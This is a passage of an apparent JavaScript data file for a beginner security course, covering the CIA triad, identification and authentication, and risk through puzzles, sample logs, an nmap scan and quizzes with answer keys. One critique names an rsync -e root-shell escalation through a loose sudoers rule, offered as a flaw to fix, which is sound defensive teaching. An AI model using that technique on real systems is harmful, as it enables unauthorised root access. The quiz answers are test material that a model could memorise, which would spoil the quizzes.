/* ===== Level 1 · Foundation ===== */
"use strict";
SEC_LEVELS.push({
  "id": "l1",
  "num": 1,
  "name": "Foundations",
  "tag": "Beginner",
  "modules": [
    {
      "id": "fundamentals",
      "title": "Security Fundamentals",
      "code": "FND",
      "skill": "Learn the CIA triad, AAA, risk basics, and how security controls stop real incidents.",
      "blurb": "Core security concepts every other module builds on: CIA triad, AAA, risk, and control types.",
      "tags": "cia triad aaa authentication authorization identification risk threat vulnerability controls administrative technical physical",
      "subs": [
        {
          "id": "cia",
          "title": "The CIA triad",
          "mins": 10,
          "puzzle": {
            "q": "A hospital backs up its patient database every night, and the backup finishes with a green checkmark. The next afternoon, ransomware hits. When the team restores the backup, the patient records are scrambled and unreadable. The backup was available when they needed it, so what actually went wrong?",
            "hint": "Think about whether having a backup copy guarantees the data was healthy before it was copied.",
            "answer": "Integrity failed before the backup ran, so the job faithfully copied corrupted files. Availability (having a copy ready) cannot fix broken integrity."
          },
          "analogy": {
            "model": "Think of the triad like a house: curtains on the windows are confidentiality, a tamper seal on the fridge is integrity, and two working doors are availability. A break-in often damages more than one at once.",
            "breaks": "A house has separate parts: opening curtains does not spoil the food. In real IT systems, one event can hit all three at once. Ransomware steals data (confidentiality), encrypts files (integrity), and locks users out (availability). Use the triad as a checklist for findings, not as three separate walls."
          },
          "practice": {
            "worked": "Look at the 04:15 line: 'app01 rsync: payroll-2026-05.csv changed on disk, size -240'. Step 1: The file shrank unexpectedly during a sync (rsync copies files between servers). Unexplained changes point to integrity. Step 2: Notice we only know the size changed, not which rows changed. That missing detail is why we need a checksum (a file fingerprint). Step 3: The file is still online, so availability is not the main issue. Result: primary failure is integrity.",
            "step2": "Now look at the 05:30 line: 'mail: pay-summary-q1.csv sent to all-staff@ (2200 rcpts)'. The file is still reachable and nobody edited it. Which CIA leg failed, and what detail in that line proves it?",
            "step2sol": "Confidentiality failed. The proof is the audience: 2,200 all-staff recipients received a payroll file meant for a small group, with no change to the file itself.",
            "step3": "You already marked the 04:03 RAID disk failure as an availability issue. Name two follow-up checks needed to confirm the system is truly healthy again, and say which CIA leg each check covers.",
            "step3sol": "1) Rebuild the RAID mirror from the healthy disk to restore availability. 2) Compare checksums on the rebuilt files against a known-good copy to verify integrity. Fixing availability without checking integrity can bring back corrupt data.",
            "blank": "Read ticket INC-2026-0412 from top to bottom. In three or four short sentences, label each of the three findings (C, I, or A), cite the timestamp that proves each one, and say which one you would fix first and why."
          },
          "critique": {
            "brief": "A teammate wrote a new incident classification rulebook. One rule will quietly hide half your findings.",
            "code": "INC RUNBOOK v2 - classification rules\n1. Data changed without approval ....... integrity\n2. Service unreachable for users ....... availability\n3. Data seen by anyone unintended ..... confidentiality\n4. If several apply, mark ONLY the first rule that matches\n   and close classification - one label per incident,\n   keeps the metrics clean",
            "fix": "Rule 4 is the bug. It forces one label per incident, even though one event can break all three legs (just like our ticket had disk loss, a shrunk payroll file, and a mass email). Stopping at the first match hides real findings and skews your metrics. Fix: label the primary failure for triage, and still record every secondary failure."
          },
          "intro": "<p>Every security question comes down to three goals: can the wrong people <strong>see</strong> the data (confidentiality), can anyone <strong>change</strong> it without detection (integrity), and can the right people <strong>reach</strong> it when needed (availability). Real incidents often break more than one at the same time, so you start by naming the main failure and pointing to the exact log line that proves it.</p>",
          "explain": "<div class=\"explain\"><h4>Why the triad exists</h4><p>Security teams need a simple way to describe what broke. The <strong>CIA triad</strong> gives you three clear buckets: <strong>Confidentiality</strong> keeps data hidden from unauthorized people. <strong>Integrity</strong> keeps data accurate and flags unauthorized changes. <strong>Availability</strong> keeps systems and files reachable when authorized users need them. Without these three labels, a failing disk, a shrinking file, and a bad email look like random bugs instead of parts of one incident.</p><h4>How each one breaks</h4><ul><li><strong>Confidentiality</strong> breaks when data leaks to the wrong audience: a public cloud bucket, a payroll file emailed to all staff, or a stolen password.</li><li><strong>Integrity</strong> breaks when data changes without approval: a file corrupted during a copy, an edited log, or a modified bank record. Spotting the change matters as much as blocking it.</li><li><strong>Availability</strong> breaks when users cannot reach a system: a dead hard drive, ransomware locking shared folders, a denial-of-service attack, or a backup that fails to restore.</li></ul><h4>Extra terms you will see on exams</h4><p>Two extensions show up often in security courses. <strong>Non-repudiation</strong> means proving who took an action (using digital signatures and audit logs) so they cannot deny it later. The <strong>Parkerian hexad</strong> adds three more ideas to CIA: <strong>possession</strong> (physical control of a device or file), <strong>authenticity</strong> (proof the data came from its claimed source), and <strong>utility</strong> (the data is still usable). If you encrypt a file and lose the key, it stays confidential, but it loses utility.</p><h4>Common traps</h4><ul><li>Pick the <strong>primary</strong> failure first. Ransomware mainly breaks availability, even if it also touches integrity and confidentiality.</li><li>Encryption protects confidentiality, not integrity by itself. Without an integrity check (like a checksum or authenticated encryption), someone can still alter ciphertext.</li><li>Backups only protect availability and integrity if the source was clean and you actually test restores.</li></ul></div>",
          "simple": {
            "title": "See it, change it, reach it",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">CONFIDENTIAL</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">UNCHANGED</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">REACHABLE</text></svg>"
          },
          "artifact": {
            "caption": "incident INC-2026-0412: storage outage, three findings",
            "type": "table",
            "body": "INC-2026-0412 · opened 2026-05-12 · severity SEV-2 · system: pgsql01\n----------------------------------------------------------------\n04:02  smartd[812]: device /dev/sdb FAILED, pending sector 4821   <span class=\"cm\"># raw disk errors</span>\n04:03  kernel: md/raid1: md0 Disk failure on sdb, disabling       <span class=\"hl\"># one disk took the volume down</span>\n04:11  backup: nightly job copied the corrupt sdb image offsite   <span class=\"cm\"># backup of a corrupt source</span>\n04:15  app01 rsync: payroll-2026-05.csv changed on disk, size -240 <span class=\"err\"># file shrank during sync</span>\n05:30  mail: pay-summary-q1.csv sent to all-staff@ (2200 rcpts)    <span class=\"cm\"># distribution slip</span>",
            "notes": "<p><span class=\"an\">Read</span>Three distinct failures in one ticket: the RAID loss is <strong>availability</strong>, the shrunken payroll file is <strong>integrity</strong> (changed without approval), and the all-staff mail is <strong>confidentiality</strong>. The backup copying the corrupt image is the detail most triage notes miss: it faithfully preserved the wrong bytes.</p>"
          },
          "diagram": {
            "title": "One incident, three triad failures",
            "svg": "<svg viewBox=\"0 0 720 180\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"260\" y=\"10\" width=\"200\" height=\"30\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"30\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">INC-2026-0412</text><line x1=\"300\" y1=\"40\" x2=\"120\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"360\" y1=\"40\" x2=\"360\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"420\" y1=\"40\" x2=\"600\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><rect x=\"20\" y=\"70\" width=\"200\" height=\"70\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"120\" y=\"98\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">Availability</text><text x=\"120\" y=\"120\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">raid1 disk loss 04:03</text><rect x=\"260\" y=\"70\" width=\"200\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"98\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"13.5\">Integrity</text><text x=\"360\" y=\"120\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">payroll.csv size -240</text><rect x=\"500\" y=\"70\" width=\"200\" height=\"70\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"600\" y=\"98\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">Confidentiality</text><text x=\"600\" y=\"120\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">all-staff mail 05:30</text></svg>"
          },
          "recall": "C = who can see it, I = who can change it undetected, A = who can reach it. One incident can break all three, so name the main failure first.",
          "quiz": [
            {
              "q": "The nightly backup copied the corrupt disk image to the offsite vault before anyone noticed the disk failure. Which CIA property did the backup step fail to protect?",
              "o": [
                "Availability: the offsite vault was unreachable during the copy window",
                "Integrity: the backup copied corrupt bytes, so the saved copy cannot be trusted",
                "Confidentiality: the backup sent data over an unencrypted network link",
                "Non-repudiation: nobody signed the backup manifest before shipping"
              ],
              "a": 1,
              "why": "A backup only preserves integrity when the source data is healthy. Copying corrupt bytes creates a corrupt backup.",
              "d": {
                "0": "The backup job finished and the vault accepted the copy, so availability of the vault was not the problem.",
                "2": "Nothing in the ticket says the transfer was unencrypted. The failure happened when corrupt disk data was copied.",
                "3": "Signing the manifest proves who ran the backup, not that the underlying bytes were healthy."
              }
            },
            {
              "q": "At 05:30, an email sent the Q1 payroll summary to an all-staff list of 2,200 people. How should you classify this finding?",
              "o": [
                "Availability: the mail server queue was slowed down by 2,200 recipients",
                "Integrity: one of the 2,200 recipients might edit the attached CSV",
                "Confidentiality: payroll data reached far more people than intended",
                "Accounting: the mail log shows who sent it, so the issue is closed"
              ],
              "a": 2,
              "why": "Sending sensitive data to unauthorized recipients is a textbook confidentiality failure.",
              "d": {
                "0": "Sending one email to 2,200 internal users is routine load and did not take the mail server offline.",
                "1": "The ticket shows no evidence that anyone altered the file; the actual harm was unauthorized viewing.",
                "3": "Knowing who sent the email helps you investigate, but it does not undo the data leak."
              }
            },
            {
              "q": "You need to map three controls to one primary CIA leg: a server-room door lock, a nightly offsite backup, and a weekly restore test. Which leg fits all three?",
              "o": [
                "Confidentiality: all three stop unauthorized people from reading data",
                "Integrity: all three detect unauthorized changes to files",
                "Availability: all three keep systems and data reachable after loss or damage",
                "None: they have nothing in common and cannot share a primary goal"
              ],
              "a": 2,
              "why": "Physical protection against hardware theft or damage, offsite backups, and tested restores all work together to keep data reachable.",
              "d": {
                "0": "Backups and restore tests are built for recovery, not for hiding data from unauthorized readers.",
                "1": "Door locks and backups do not primarily check whether file contents were silently altered.",
                "3": "While controls can support secondary goals, all three here directly protect your ability to keep or recover access."
              }
            },
            {
              "q": "A company encrypts its customer archive with strong AES-256 encryption, then permanently loses the decryption key. Under the Parkerian hexad, which property was lost?",
              "o": [
                "Confidentiality: outsiders can now read the archive",
                "Availability: the file disappeared from the server",
                "Utility: the data is intact and secret, but nobody can use it",
                "Integrity: the archive bytes were altered after encryption"
              ],
              "a": 2,
              "why": "Utility means data is in a usable form. Without the key, encrypted data is still intact and confidential, just unusable.",
              "d": {
                "0": "Confidentiality is still intact because nobody without the key can read the encrypted data.",
                "1": "The file is still stored and reachable on disk; the issue is that its encrypted format is no longer usable.",
                "3": "Losing a key does not modify the stored bytes, so integrity is untouched."
              }
            }
          ]
        },
        {
          "id": "aaa",
          "title": "Identification, authentication & authorization",
          "mins": 12,
          "puzzle": {
            "q": "A company deactivates a departing contractor's office keycard so they can no longer enter the building. The next morning, the contractor still signs into the payroll website from home and downloads salary files. Why did blocking the front door not stop them?",
            "hint": "Proving who you are and checking what you are allowed to do happen separately in every system.",
            "answer": "Disabling the building badge only removed physical access. Their online account and permissions (authentication and authorization) were never revoked."
          },
          "analogy": {
            "model": "Think of AAA like entering a concert venue: saying your name at the door is identification, showing your photo ID is authentication, checking your wristband for backstage access is authorization, and the ticket scanner log is accounting.",
            "breaks": "At a venue, you usually check in once at the front gate. On a server, different tools check different gates. SSH might accept your key to let you in, while sudo still checks its own rule file before letting you run a specific command."
          },
          "practice": {
            "worked": "Look at the 09:14:18 sudo line: 'svc_backup : command not allowed ; COMMAND=/usr/bin/systemctl restart nginx'. Step 1: Identify who acted (svc_backup). Step 2: Ask if authentication failed. No, sudo only checks command rules after accepting who is calling. Step 3: 'command not allowed' means sudoers policy blocked systemctl. Result: this is an authorization failure, not a password or key failure.",
            "step2": "Look at the first two lines at 09:14:02: 'Accepted publickey for svc_backup' and 'session opened for user svc_backup(uid=998)'. Which of those two lines actually proves authentication succeeded?",
            "step2sol": "The 'Accepted publickey for svc_backup' line proves authentication. It shows the SSH key matched the account. 'session opened' only records that the session started afterward.",
            "step3": "An admin wants to stop the 09:14:18 denial by editing /etc/sudoers to allow systemctl restart nginx. Name which AAA gate they are changing, and name one risk of widening it too far.",
            "step3sol": "They are changing authorization (what svc_backup is permitted to run). The risk is privilege creep: if they allow all of systemctl instead of one exact command, a compromised backup account could stop security services or run arbitrary units.",
            "blank": "Walk through the artifact log from top to bottom and map each line to Identification, Authentication, Authorization, or Accounting in one short sentence per line."
          },
          "critique": {
            "brief": "Ops approved this sudoers rule for a backup service account. Spot the hidden danger.",
            "code": "# /etc/sudoers.d/svc_backup - reviewed and approved by ops\nsvc_backup ALL=(root) NOPASSWD: /usr/bin/rsync\n# note: rsync only copies files, it cannot open a shell",
            "fix": "The comment is wrong: rsync has a -e flag that runs any shell command you pass to it (for example, rsync -e 'sh -c ...'). Because the rule allows /usr/bin/rsync with any arguments as root, anyone who compromises svc_backup gets an instant root shell. Fix: restrict the exact arguments allowed or wrap the backup in a root-owned script with fixed paths."
          },
          "intro": "<p>Every access check follows three steps in order: <strong>Identification</strong> (claiming who you are), <strong>Authentication</strong> (proving it), and <strong>Authorization</strong> (checking what you are allowed to do). <strong>Accounting</strong> logs the whole sequence. When access fails, knowing which step rejected the user tells you exactly which config file to check.</p>",
          "explain": "<div class=\"explain\"><h4>The four gates in order</h4><p>Security logs make much more sense when you separate the four steps of <strong>AAA</strong> (plus identification):</p><ul><li><strong>Identification</strong>: stating a username or account ID (like <code>svc_backup</code> or UID 998). Anyone can claim a name.</li><li><strong>Authentication</strong>: proving you own that identity using something you know (password), something you have (SSH key or hardware token), or something you are (biometrics).</li><li><strong>Authorization</strong>: checking policy to see what that verified user is allowed to do (for example, which commands <code>sudoers</code> permits).</li><li><strong>Accounting</strong>: writing down what happened (timestamps, usernames, source IPs, and commands) in logs like <code>auth.log</code>.</li></ul><h4>Reading the log lines</h4><p>In Linux, <code>sshd</code> (the SSH login service) handles remote login authentication, while <code>PAM</code> (Pluggable Authentication Modules) opens the session and checks account rules. Later, when the user runs <code>sudo</code>, Linux checks <code>/etc/sudoers</code> for authorization. A log line saying <code>command not allowed</code> means authentication already succeeded, and authorization blocked the command.</p><h4>Common traps</h4><ul><li>A <code>session opened</code> line means login finished, not how the user proved their identity. Look one line earlier for <code>Accepted publickey</code> or <code>Accepted password</code>.</li><li>Giving a service account <code>NOPASSWD: ALL</code> in sudoers skips password prompts and grants full root control. Always limit commands to the exact path and arguments needed.</li><li>Accounting logs an incident, but logging alone never stops a breach.</li></ul></div>",
          "simple": {
            "title": "Claim, prove, permit",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">IDENTIFY</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">AUTHENTICATE</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">AUTHORIZE</text></svg>"
          },
          "artifact": {
            "caption": "/var/log/auth.log: one identity, three decision points",
            "type": "log",
            "body": "May 12 09:14:02 app01 sshd[2101]: Accepted publickey for svc_backup from 10.0.0.40 port 55122 ssh2: RSA SHA256:3kQ9...\nMay 12 09:14:02 app01 sshd[2101]: pam_unix(sshd:session): session opened for user svc_backup(uid=998)\n<span class=\"err\">May 12 09:14:10 app01 sudo: pam_unix(sudo:auth): authentication failure; user=svc_backup</span>\n<span class=\"hl\">May 12 09:14:18 app01 sudo: svc_backup : command not allowed ; TTY=pts/1 ; COMMAND=/usr/bin/systemctl restart nginx</span>\nMay 12 09:15:40 app01 sudo: svc_backup : TTY=pts/1 ; PWD=/var/backups ; USER=root ; COMMAND=/usr/bin/rsync",
            "notes": "<p><span class=\"an\">Read</span>The 09:14:10 line is an <strong>authentication</strong> failure: the password typed at the sudo prompt was wrong. The 09:14:18 line is different: the password was accepted, but sudo policy rejects <strong>/usr/bin/systemctl</strong>: an <strong>authorization</strong> decision. Same identity, two distinct gates, two different fixes.</p>"
          },
          "diagram": {
            "title": "Three gates, evaluated in order",
            "svg": "<svg viewBox=\"0 0 720 160\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"55\" width=\"150\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"95\" y=\"77\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">Identification</text><text x=\"95\" y=\"94\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">claim: svc_backup</text><line x1=\"170\" y1=\"80\" x2=\"215\" y2=\"80\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><polygon points=\"215,80 205,75 205,85\" fill=\"hsl(217 28% 55%)\"/><rect x=\"215\" y=\"55\" width=\"150\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"290\" y=\"77\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">Authentication</text><text x=\"290\" y=\"94\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">PAM: prove it</text><line x1=\"365\" y1=\"80\" x2=\"410\" y2=\"80\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><polygon points=\"410,80 400,75 400,85\" fill=\"hsl(217 28% 55%)\"/><rect x=\"410\" y=\"55\" width=\"150\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"485\" y=\"77\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"13.5\">Authorization</text><text x=\"485\" y=\"94\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">sudoers: what may run</text><line x1=\"560\" y1=\"80\" x2=\"605\" y2=\"80\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><polygon points=\"605,80 595,75 595,85\" fill=\"hsl(217 28% 55%)\"/><rect x=\"605\" y=\"55\" width=\"95\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"652\" y=\"77\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">Accounting</text><text x=\"652\" y=\"94\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">auth.log</text></svg>"
          },
          "recall": "Identify = claim a name, Authenticate = prove it, Authorize = check permissions, Account = log it. Check which gate failed before editing config.",
          "quiz": [
            {
              "q": "The log shows 'command not allowed ; TTY=pts/1 ; COMMAND=/usr/bin/systemctl restart nginx' for svc_backup. Did authentication succeed?",
              "o": [
                "No: PAM rejected the password at 09:14:18, so nothing ran",
                "Yes: this is an authorization denial because sudo policy blocks systemctl for this user",
                "Yes: SSH accepted the key earlier, so sudo automatically approves every command",
                "Cannot tell: sudo never logs whether a command was allowed or denied"
              ],
              "a": 1,
              "why": "'command not allowed' is sudo's authorization message: it knows who the user is, and policy forbids that specific command.",
              "d": {
                "0": "A password failure logs an authentication failure, not 'command not allowed'.",
                "2": "SSH only handles login. Sudo checks its own authorization rules for each privileged command.",
                "3": "Sudo explicitly logs 'command not allowed' whenever policy rejects a command."
              }
            },
            {
              "q": "svc_backup has UID 998 on this server. Which log line proves its identity was actually verified rather than just claimed?",
              "o": [
                "The 'session opened' line, because sessions only open after a password check",
                "The 'Accepted publickey for svc_backup' line, because the SSH key proof matched the account",
                "The 'USER=root' field, because sudo vouches for the target account",
                "The 'TTY=pts/1' field, because a terminal proves a human typed a password"
              ],
              "a": 1,
              "why": "'Accepted publickey' is the exact authentication event showing cryptographic proof matched svc_backup.",
              "d": {
                "0": "'session opened' happens after authentication and does not tell you how the user was verified.",
                "2": "'USER=root' only names the target account sudo tried to switch into, not how svc_backup proved its identity.",
                "3": "A TTY just means a terminal device was attached; it does not prove authentication succeeded."
              }
            },
            {
              "q": "An admin edits /etc/sudoers so svc_backup is allowed to run 'systemctl restart nginx'. Which AAA function did they change?",
              "o": [
                "Authentication: svc_backup now uses a stronger SSH key",
                "Authorization: the list of commands sudo allows for svc_backup grew",
                "Identification: the account received a new username and UID",
                "Accounting: sudo now writes logs in a different format"
              ],
              "a": 1,
              "why": "Changing which commands an account can run updates authorization policy.",
              "d": {
                "0": "Nothing changed about how svc_backup proves its identity at login.",
                "2": "The account name and UID stayed exactly the same.",
                "3": "Sudo's logging behavior did not change; only the allowed command list changed."
              }
            },
            {
              "q": "An audit finds svc_backup's sudo rule was widened to '(root) NOPASSWD: ALL', and someone used it to read /etc/shadow (the password hash file). Which CIA property broke?",
              "o": [
                "Availability: /etc/shadow was locked while it was read",
                "Integrity: reading the file changed its contents",
                "Confidentiality: a root-only file was exposed through overly broad authorization",
                "None: sudo logged the command, so there is no security incident"
              ],
              "a": 2,
              "why": "Reading a restricted root file without legitimate need is a confidentiality breach enabled by weak authorization.",
              "d": {
                "0": "Reading a file does not make the system or file unavailable.",
                "1": "The file was only read, not modified, so integrity was not broken.",
                "3": "Logging the breach (accounting) helps you detect it, but the secret hashes were still exposed."
              }
            }
          ]
        },
        {
          "id": "risk",
          "title": "Threats, vulnerabilities & risk",
          "mins": 10,
          "puzzle": {
            "q": "A company scans its public website every Monday morning and sees '0 critical issues.' On Wednesday, attackers break in using a brand-new software bug that was only discovered on Tuesday. Why did Monday's clean report not mean the site was risk-free?",
            "hint": "Can a checklist catch a flaw nobody knew existed when the scan ran?",
            "answer": "A scan only checks for known flaws at a single point in time. Risk changes whenever a new threat or newly discovered vulnerability appears."
          },
          "analogy": {
            "model": "Think of risk like crossing a busy street blindfolded: oncoming traffic is the threat, the blindfold is the vulnerability, how often cars pass is likelihood, and getting hit is impact.",
            "breaks": "Cars do not actively search for blindfolded pedestrians. On the internet, automated bots scan every public IP address around the clock. An exposed service does not wait for bad luck; scanners usually find it within minutes."
          },
          "practice": {
            "worked": "Look at the Nmap line for port 3306: 'MySQL 5.7.40' open on public IP 203.0.113.50. Step 1: Vulnerability = an end-of-life database exposed to the public internet. Step 2: Threat = automated scanners and attackers probing port 3306. Step 3: Risk = high likelihood (publicly reachable) times high impact (direct database access). Fix: close port 3306 to the internet and only allow internal app servers.",
            "step2": "Now look at port 3389 (RDP) in the same scan. A developer says, 'Only IT knows the password, so there is no vulnerability.' What weakness are they ignoring?",
            "step2sol": "Exposing RDP directly to the public internet is itself a vulnerability: bots constantly brute-force logins and exploit RDP bugs. RDP should sit behind a VPN or bastion host, not on a public IP.",
            "step3": "Pick the best risk response (mitigate, transfer, avoid, or accept) for the open MySQL port, and explain your choice in one sentence.",
            "step3sol": "Mitigate (or avoid external exposure): restrict port 3306 to internal hosts with a firewall and upgrade MySQL to a supported version, which directly cuts likelihood.",
            "blank": "Using the Nmap scan in the artifact, pick the two riskiest open ports. For each one, name the threat, the vulnerability, and one concrete fix."
          },
          "critique": {
            "brief": "A company drafted a new Risk Register policy. One rule will make real risks disappear on paper without being fixed.",
            "code": "RISK REGISTER POLICY v1\n- All findings reviewed quarterly by the security team.\n- Findings not re-confirmed within 90 days are\n  automatically closed as RESOLVED to keep backlog small.",
            "fix": "Auto-closing unreviewed findings as 'RESOLVED' is dangerous. If nobody re-tests a bug within 90 days, the vulnerability is still sitting in production while the dashboard reports everything is fixed. Fix: mark overdue items as 'STALE' or 'NEEDS RETEST' and escalate them instead of closing them."
          },
          "intro": "<p>Teams often confuse three words: a <strong>threat</strong> (who or what could cause harm), a <strong>vulnerability</strong> (a weakness they can exploit), and <strong>risk</strong> (how likely that harm is and how bad it would be). Risk needs both likelihood and impact. Saying 'nothing happened yet' does not mean risk is zero.</p>",
          "explain": "<div class=\"explain\"><h4>Separating threat, vulnerability, and risk</h4><ul><li><strong>Threat</strong>: any actor or event that can cause harm (automated bots, ransomware groups, insiders, or hardware failure).</li><li><strong>Vulnerability</strong>: a weakness a threat can use (an unpatched server, a weak password, or a database left open to the internet).</li><li><strong>Risk</strong>: the combination of <strong>likelihood</strong> (how probable an attack is) and <strong>impact</strong> (how much damage it causes).</li></ul><h4>Reading a port scan like an analyst</h4><p>In the artifact, <code>nmap -sV</code> checks open ports and software versions on a public IP. Seeing <strong>MySQL 5.7.40</strong> (an end-of-life database with no security patches) or <strong>RDP on port 3389</strong> (remote desktop login) exposed directly to the internet is high risk. Why? Likelihood is high because bots scan ports 3306 and 3389 nonstop, and impact is high because a breach exposes customer data or full server control.</p><h4>How teams handle risk</h4><p>Once you measure a risk, you pick one of four responses: <strong>Mitigate</strong> (fix or reduce it, like closing port 3306), <strong>Transfer</strong> (shift financial impact, like cyber insurance), <strong>Avoid</strong> (turn off the risky service completely), or <strong>Accept</strong> (formally document and live with a low risk).</p><h4>Common traps</h4><ul><li>'No one has hacked us yet' is not proof of low risk. It only means you have been lucky so far.</li><li>A vulnerability with no realistic path to exploit has lower likelihood, while an internet-facing service has very high likelihood.</li></ul></div>",
          "simple": {
            "title": "Threat meets weakness",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">THREAT</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">VULNERABILITY</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">RISK</text></svg>"
          },
          "artifact": {
            "caption": "nmap -sV scan of web01 (203.0.113.50)",
            "type": "terminal",
            "body": "$ nmap -sV 203.0.113.50\nStarting Nmap 7.94 ( https://nmap.org )\nPORT      STATE SERVICE  VERSION\n22/tcp    open  ssh      OpenSSH 9.2p1 Debian\n80/tcp    open  http     nginx 1.22.1\n443/tcp   open  ssl/http nginx 1.22.1\n<span class=\"err\">3306/tcp  open  mysql    MySQL 5.7.40</span>\n<span class=\"hl\">3389/tcp  open  ms-wbt-server? Microsoft Terminal Services (proxy to 10.0.4.11)</span>\nNmap done: 1 IP address (1 host up) scanned in 12.84 seconds",
            "notes": "<p><span class=\"an\">Read</span>A database service on a public address, running an end-of-life 5.7 release, is unpatched and externally reachable: weakness plus exposure. The forwarded RDP port is the highest-likelihood target: internet-facing 3389 is probed constantly. Neither line proves compromise; they size the <strong>risk</strong>.</p>"
          },
          "recall": "Threat = who/what attacks. Vulnerability = the weakness. Risk = likelihood x impact. 'Nothing happened yet' is luck, not low risk.",
          "quiz": [
            {
              "q": "Your scan shows MySQL 5.7.40 answering on port 3306 on a public IP. Which statement describes the risk accurately?",
              "o": [
                "No risk: the scan saw no active attacker, so the port is safe",
                "High risk: an end-of-life database is exposed directly to the public internet",
                "Threat only: without a named hacker group, there is no risk to log",
                "Availability risk only: MySQL cannot leak data over the network"
              ],
              "a": 1,
              "why": "An unpatched, end-of-life database on a public IP combines high likelihood (constant internet scanning) with high impact (data theft).",
              "d": {
                "0": "Not seeing an active attack during a quick scan does not make an exposed database safe.",
                "2": "Automated internet bots are a constant threat; you do not need a named attacker to have real risk.",
                "3": "An exposed database threatens confidentiality, integrity, and availability all at once."
              }
            },
            {
